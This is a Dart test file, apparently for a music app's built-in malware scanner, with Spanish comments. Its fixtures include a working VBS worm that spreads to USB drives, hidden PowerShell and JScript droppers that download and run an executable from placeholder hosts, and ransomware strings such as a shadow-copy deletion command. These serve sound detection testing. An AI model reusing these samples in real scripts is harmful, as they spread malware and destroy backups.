import 'dart:math';
import 'dart:typed_data';

import 'package:flutter_test/flutter_test.dart';

import 'package:tk_music/domain/security/apk_analyzer.dart';
import 'package:tk_music/domain/security/file_inspector.dart';
import 'package:tk_music/domain/security/pe_analyzer.dart';
import 'package:tk_music/domain/security/script_analyzer.dart';
import 'package:tk_music/domain/security/security_finding.dart';
import 'package:tk_music/domain/security/threat_engine.dart';

/// Un programa de Windows sintético (formato PE32 real, sin código que
/// haga nada): dos secciones, las funciones importadas pedidas y, si se
/// quiere, textos, firma o código cifrado.
Uint8List buildPe({
  List<String> imports = const [],
  List<String> sections = const ['.text', '.rdata'],
  String extraText = '',
  bool signed = false,
  bool encryptedCode = false,
}) {
  final bytes = Uint8List(0x3800);
  final data = ByteData.sublistView(bytes);
  void ascii(int at, String text) {
    for (var i = 0; i < text.length; i++) {
      bytes[at + i] = text.codeUnitAt(i);
    }
  }

  ascii(0, 'MZ');
  data.setUint32(0x3C, 0x80, Endian.little);
  ascii(0x80, 'PE');
  const coff = 0x84;
  data.setUint16(coff, 0x14C, Endian.little);
  data.setUint16(coff + 2, 2, Endian.little);
  data.setUint32(coff + 4, 1700000000, Endian.little);
  data.setUint16(coff + 16, 0xE0, Endian.little);
  data.setUint16(coff + 18, 0x0102, Endian.little);
  const optional = coff + 20;
  data.setUint16(optional, 0x10B, Endian.little);
  data.setUint32(optional + 16, 0x1000, Endian.little); // entrada en .text
  data.setUint32(optional + 92, 16, Endian.little);
  data.setUint32(optional + 96 + 8, 0x4000, Endian.little); // importaciones
  data.setUint32(optional + 96 + 12, 40, Endian.little);
  if (signed) {
    data.setUint32(optional + 96 + 32, 0x3700, Endian.little);
    data.setUint32(optional + 96 + 36, 8, Endian.little);
  }
  const table = optional + 0xE0;
  void section(
      int i, String name, int va, int vsize, int raw, int rawSize, int flags) {
    final at = table + i * 40;
    ascii(at, name);
    data.setUint32(at + 8, vsize, Endian.little);
    data.setUint32(at + 12, va, Endian.little);
    data.setUint32(at + 16, rawSize, Endian.little);
    data.setUint32(at + 20, raw, Endian.little);
    data.setUint32(at + 36, flags, Endian.little);
  }

  section(0, sections[0], 0x1000, 0x3000, 0x400, 0x2400, 0x60000020);
  section(1, sections[1], 0x4000, 0x1000, 0x2800, 0x1000, 0x40000040);
  if (encryptedCode) {
    final random = Random(7);
    for (var i = 0x400; i < 0x2800; i++) {
      bytes[i] = random.nextInt(256);
    }
  }
  // Importaciones de KERNEL32.dll.
  int file(int rva) => rva - 0x4000 + 0x2800;
  data.setUint32(file(0x4000), 0x4100, Endian.little);
  data.setUint32(file(0x4000) + 12, 0x4080, Endian.little);
  data.setUint32(file(0x4000) + 16, 0x4100, Endian.little);
  ascii(file(0x4080), 'KERNEL32.dll');
  for (var i = 0; i < imports.length; i++) {
    final hint = 0x4200 + i * 0x40;
    data.setUint32(file(0x4100) + i * 4, hint, Endian.little);
    ascii(file(hint) + 2, imports[i]);
  }
  ascii(0x3400, extraText);
  return bytes;
}

const _benign = [
  'GetModuleHandleA', 'ExitProcess', 'CreateFileW', 'ReadFile', //
  'WriteFile', 'CloseHandle', 'GetCommandLineW', 'HeapAlloc', 'GetKeyState',
];
const _injector = [
  'OpenProcess', 'VirtualAllocEx', 'WriteProcessMemory', //
  'CreateRemoteThread', 'CloseHandle',
];
// Partido en dos para que el texto no quede entero en el código fuente.
const _ransomNote = 'Your files have ' 'been encrypted';
const _deleteBackups = 'vssadmin ' 'delete shadows';

int _score(List<Indicator> found) => found.fold(0, (sum, i) => sum + i.weight);

FileFacts _facts(String name, List<int> head, {bool atRoot = false}) =>
    FileFacts(
      id: 'E:/$name',
      name: name,
      location: 'E:',
      size: head.length,
      head: head.length > 4096 ? head.sublist(0, 4096) : head,
      atRoot: atRoot,
    );

void main() {
  group('programas de Windows', () {
    test('lee la estructura: secciones, funciones y firma', () {
      final pe = parsePe(buildPe(imports: _injector, signed: true))!;
      expect(pe.sections.map((s) => s.name), ['.text', '.rdata']);
      expect(
          pe.functionNames, containsAll(['writeprocessmemory', 'openprocess']));
      expect(pe.imports.first, startsWith('kernel32.dll!'));
      expect(pe.signed, isTrue);
      expect(pe.is64, isFalse);
      expect(pe.sectionAt(pe.entryPoint)!.name, '.text');
    });

    test('un programa común no es sospechoso', () {
      final bytes = buildPe(imports: _benign);
      expect(
          _score(peIndicators(parsePe(bytes)!, bytes)), lessThan(warningScore));
    });

    test('empaquetado + se mete en otros procesos = peligroso', () {
      final bytes = buildPe(imports: _injector, sections: ['UPX0', 'UPX1']);
      final found = peIndicators(parsePe(bytes)!, bytes);
      expect(_score(found), greaterThanOrEqualTo(dangerScore));
      expect(found.map((f) => f.reason).join(),
          allOf(contains('UPX'), contains('otros programas')));
    });

    test('código cifrado cuenta, pero no dos veces si ya es UPX', () {
      final plain = buildPe(imports: _benign, encryptedCode: true);
      expect(peIndicators(parsePe(plain)!, plain).single.reason,
          contains('cifrado'));
      final upx = buildPe(
          imports: _benign, encryptedCode: true, sections: ['UPX0', 'UPX1']);
      expect(peIndicators(parsePe(upx)!, upx).single.reason, contains('UPX'));
    });

    test('secuestro de archivos: peligroso aunque esté firmado', () {
      final bytes = buildPe(
          imports: _benign,
          signed: true,
          extraText: '$_ransomNote\x00$_deleteBackups');
      expect(_score(peIndicators(parsePe(bytes)!, bytes)),
          greaterThanOrEqualTo(dangerScore));
    });

    test('firmado por su fabricante y sin nada grave: no se marca', () {
      final bytes = buildPe(imports: _injector, signed: true);
      expect(peIndicators(parsePe(bytes)!, bytes), isEmpty);
    });

    test('un archivo roto o que no es un programa no rompe nada', () {
      expect(parsePe(Uint8List.fromList('MZ roto'.codeUnits)), isNull);
      final broken = buildPe(imports: _injector);
      ByteData.sublistView(broken).setUint32(0x3C, 0x7FFFFFFF, Endian.little);
      expect(parsePe(broken), isNull);
      expect(parsePe(Uint8List.fromList(List.filled(100, 7))), isNull);
    });

    test('entropía: ceros = 0, bytes al azar ≈ 8', () {
      expect(shannonEntropy(List.filled(1000, 0)), 0);
      final random = Random(1);
      expect(
          shannonEntropy(
              [for (var i = 0; i < 100000; i++) random.nextInt(256)]),
          greaterThan(7.9));
    });
  });

  group('scripts', () {
    test('el virus de acceso directo (VBS) es peligroso', () {
      const worm = '''
Set fso = CreateObject("Scripting.FileSystemObject")
For Each d In fso.Drives
  If d.DriveType = 1 Then
    fso.CopyFile WScript.ScriptFullName, d.Path & "\\x.vbs"
    Set sh = CreateObject("WScript.Shell")
    Set lnk = sh.CreateShortcut(d.Path & "\\Musica.lnk")
    sh.Run "attrib +h +s " & d.Path & "\\Musica", 0
  End If
Next
''';
      final found = scriptIndicators(worm);
      expect(_score(found), greaterThanOrEqualTo(dangerScore));
      expect(found.first.reason, contains('pendrives'));
    });

    test('PowerShell escondido que baja y ejecuta', () {
      final script = 'powershell -w hidden -enc ${'QQBCAEMA' * 10} ; '
          '(New-Object Net.WebClient).DownloadFile("http://x/a.exe","a.exe"); '
          'Start-Process a.exe';
      expect(
          _score(scriptIndicators(script)), greaterThanOrEqualTo(dangerScore));
    });

    test('un script común no es sospechoso', () {
      const backup = '@echo off\r\n'
          'xcopy "C:\\Users\\yo\\Music" "E:\\Respaldo" /s /y\r\n'
          'echo Listo\r\n';
      expect(_score(scriptIndicators(backup)), lessThan(warningScore));
    });
  });

  group('JavaScript: web vs. Windows', () {
    // Como las librerías que se usan en páginas (pdfmake, jsPDF…): fuentes
    // en base64, eval y fromCharCode, pero nada de Windows.
    final webLibrary =
        'var vfs={"Roboto.ttf":"${'AAEAAAASAQAABAAgR0RFRrRCsIIAAjWsAAACYkdQT1MH' * 12}"};'
        'function f(s){return eval(s)} '
        '${'String.fromCharCode(65,66);' * 10}'
        'x.run(a, 0);';

    test('una librería web no se analiza ni se marca', () {
      expect(
          needsDeepAnalysis('pdfmake.min.js', webLibrary.codeUnits), isFalse);
      expect(
          evaluateFile(EngineInput(
              facts: _facts('pdfmake.min.js', webLibrary.codeUnits))),
          isEmpty);
    });

    test('un .js que usa Windows para bajar y ejecutar es peligroso', () {
      const dropper = 'var x = new ActiveXObject("MSXML2.XMLHTTP");'
          'x.open("GET","http://ejemplo/a.exe",false); x.send();'
          'var s = new ActiveXObject("ADODB.Stream"); s.SaveToFile("a.exe");'
          'new ActiveXObject("WScript.Shell").Run("a.exe", 0);';
      expect(needsDeepAnalysis('factura.js', dropper.codeUnits), isTrue);
      final result = evaluateFile(EngineInput(
        facts: _facts('factura.js', dropper.codeUnits),
        body: Uint8List.fromList(dropper.codeUnits),
      ));
      expect(result.single.kind, ThreatKind.suspiciousScript);
      expect(result.single.detail, contains('baja programas'));
    });

    test('un .bat común no se muestra; en la raíz del pendrive, aviso suave',
        () {
      final bat = Uint8List.fromList('@echo off\r\ngradle build\r\n'.codeUnits);
      expect(
          evaluateFile(
              EngineInput(facts: _facts('gradlew.bat', bat), body: bat)),
          isEmpty);
      final atRoot = evaluateFile(EngineInput(
              facts: _facts('gradlew.bat', bat, atRoot: true), body: bat))
          .single;
      expect(atRoot.level, ThreatLevel.info);
    });
  });

  group('apps de Android', () {
    List<int> manifest(List<String> permissions) => [
          0x03, 0x00, 0x08, 0x00, // cabecera AXML (resumida)
          for (final p in permissions) ...[
            p.length,
            0x00,
            for (final unit in p.codeUnits) ...[unit, 0x00],
            0x00,
            0x00,
          ],
        ];

    test('SMS + accesibilidad = peligrosa', () {
      final found = apkIndicators(manifest([
        'android.permission.INTERNET',
        'android.permission.RECEIVE_SMS',
        'android.permission.BIND_ACCESSIBILITY_SERVICE',
      ]));
      expect(_score(found), greaterThanOrEqualTo(dangerScore));
    });

    test('una app normal no es sospechosa', () {
      final found = apkIndicators(manifest([
        'android.permission.INTERNET',
        'android.permission.READ_MEDIA_AUDIO',
        'android.permission.WAKE_LOCK',
      ]));
      expect(found, isEmpty);
    });
  });

  group('veredicto del motor', () {
    test('virus conocido por su huella: manda sobre todo lo demás', () {
      final result = evaluateFile(EngineInput(
        facts: _facts('tema.mp3', 'ID3'.codeUnits),
        knownMalware: 'NanoCore',
      ));
      expect(result.single.kind, ThreatKind.knownMalware);
      expect(result.single.detail, contains('NanoCore'));
    });

    test('doble extensión + comportamiento de virus: un solo hallazgo', () {
      final body = buildPe(imports: _injector, sections: ['UPX0', 'UPX1']);
      final result = evaluateFile(EngineInput(
        facts: _facts('Tema nuevo.mp3.exe', body),
        body: body,
      ));
      expect(result, hasLength(1));
      expect(result.single.kind, ThreatKind.suspiciousProgram);
      expect(result.single.level, ThreatLevel.danger);
      expect(result.single.detail,
          allOf(contains('otros programas'), contains('doble extensión')));
    });

    test('un programa firmado y común en una carpeta no se marca', () {
      final body = buildPe(imports: _benign, signed: true);
      expect(
          evaluateFile(
              EngineInput(facts: _facts('instalador.exe', body), body: body)),
          isEmpty);
      // Sin firma, queda un aviso suave (no una alarma).
      final unsigned = buildPe(imports: _benign);
      final loose = evaluateFile(EngineInput(
              facts: _facts('instalador.exe', unsigned, atRoot: true),
              body: unsigned))
          .single;
      expect(loose.kind, ThreatKind.dangerousFile);
      expect(loose.level, ThreatLevel.info);
    });

    test('qué archivos se miran por dentro y a cuáles se les saca huella', () {
      expect(needsDeepAnalysis('x.exe', const []), isTrue);
      expect(needsDeepAnalysis('x.vbs', const []), isTrue);
      expect(needsDeepAnalysis('x.mp3', 'MZ'.codeUnits), isTrue);
      expect(needsDeepAnalysis('x.mp3', 'ID3'.codeUnits), isFalse);
      expect(needsSignature('x.mp3', 'ID3'.codeUnits), isFalse);
      expect(needsSignature('foto.jpg', const [0xFF, 0xD8, 0xFF]), isFalse);
      expect(needsSignature('documento.pdf', '%PDF'.codeUnits), isTrue);
    });
  });
}
